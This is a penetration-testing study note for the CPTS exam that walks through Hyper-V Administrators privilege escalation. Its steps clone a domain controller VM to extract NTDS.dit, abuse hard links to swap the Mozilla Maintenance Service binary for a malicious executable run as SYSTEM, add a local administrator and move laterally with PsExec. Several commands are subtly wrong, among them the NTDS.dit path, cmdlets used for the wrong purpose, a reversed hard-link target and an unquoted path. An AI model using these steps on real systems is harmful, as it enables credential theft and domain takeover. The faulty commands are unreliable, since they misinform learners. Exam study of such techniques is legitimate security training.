---
tags:
  - cpts
  - penetration-testing
  - hyper-v-administrators-privilege-escalation
date: "{{DATE}}"
status: complete
difficulty: intermediate

# Hyper-V Administrators Privilege Escalation

> **🎯 Objective:** Understand and exploit the risks associated with Hyper-V administrators in virtualized environments.

---

## 📋 Overview

Hyper-V administrators have full access to all Hyper-V features. If domain controllers are virtualized, members should be considered as having Domain Admin privileges due to their ability to clone VMs and extract NTDS.dit offline.

**Key Concepts:**
- Hyper-V Administrators
- Virtual Machine Cloning
- Hard Link Exploitation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Identify virtualized domain controllers
Get-VM -Name "DC01"
```

### Service-Specific Enumeration
```bash
# Enumerate Hyper-V services and configurations
Get-WindowsFeature -Name *Hyper-V*
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Domain Controller VM Compromise | Full domain compromise potential | Critical |
| Hard Link Exploitation (CVE-2018-0952/CVE-2019-0841) | Gain full permissions on SYSTEM files | High |

### Misconfiguration Checklist
- [ ] Hyper-V Administrators group membership is overly broad
- [ ] Domain controllers are virtualized without proper security controls
- [ ] Hard link exploitation techniques are not mitigated

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: VM Cloning Attack
```bash
# Clone live Domain Controller VM
New-VM -Name "DC01_Clone" -VHDPath "C:\VirtualHardDisks\DC01.vhdx"

# Mount virtual disk offline
Mount-WindowsImage -ImagePath "C:\VirtualHardDisks\DC01_Clone.vhdx" -Index 1

# Extract NTDS.dit from mounted filesystem
Copy-Item -Path "C:\Windows\System32\config\NTDS.dit" -Destination "C:\Extracted\NTDS.dit"
```

### Attack Vector 2: Hard Link Exploitation
```bash
# Create hard link to protected SYSTEM file
cmd /c mklink /H "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe" "C:\Windows\System32\drivers\etc\hosts"

# Take ownership of target file
takeown /F "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"

# Replace with malicious executable
copy C:\malicious.exe C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe

# Start service for SYSTEM execution
sc.exe start MozillaMaintenance
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Gain full permissions on SYSTEM files
whoami /priv
net localgroup administrators
```

### Persistence & Lateral Movement
```bash
# Add user to local administrators group
net localgroup administrators username /add

# Use PsExec for lateral movement
psexec \\target -u username -p password cmd.exe
```

---

## 🗺️ Exam Mental Model

```text
Hyper-V Administrators -> VM Cloning Attack -> Extract NTDS.dit -> Domain Compromise
Hyper-V Administrators -> Hard Link Exploitation -> Gain SYSTEM Permissions -> Privilege Escalation
```

> [!SUCCESS] Hyper-V Rule of Thumb
> Always monitor and restrict access to the Hyper-V Administrators group in virtualized environments.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| VM Cloning Activities | Monitor for unexpected VM creation/deletion | Regularly update Windows security patches (March 2020+) |
| Hard Link Creation Attempts | Watch for unusual file permissions changes | Restrict Hyper-V Administrators membership and monitor VM operations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Hyper-V Administrators can potentially gain Domain Admin access on virtualized DCs.
> 2. VM cloning attacks are the most reliable vector for privilege escalation.
> 3. Hard link exploitation techniques have been patched since March 2020.
> 4. Virtualization security is critical to protect against domain compromise.

---

## 🔗 Related Topics

- [[Hyper-V Security Best Practices]]
- [[Virtual Machine Management]]
- [[Privilege Escalation Techniques]]

---

## 🧪 Practice

- [ ] HTB Room: Hyper-V PrivEsc
- [ ] CTF Challenge: Virtualization Attack
- [ ] Reproduce exploit manually without tools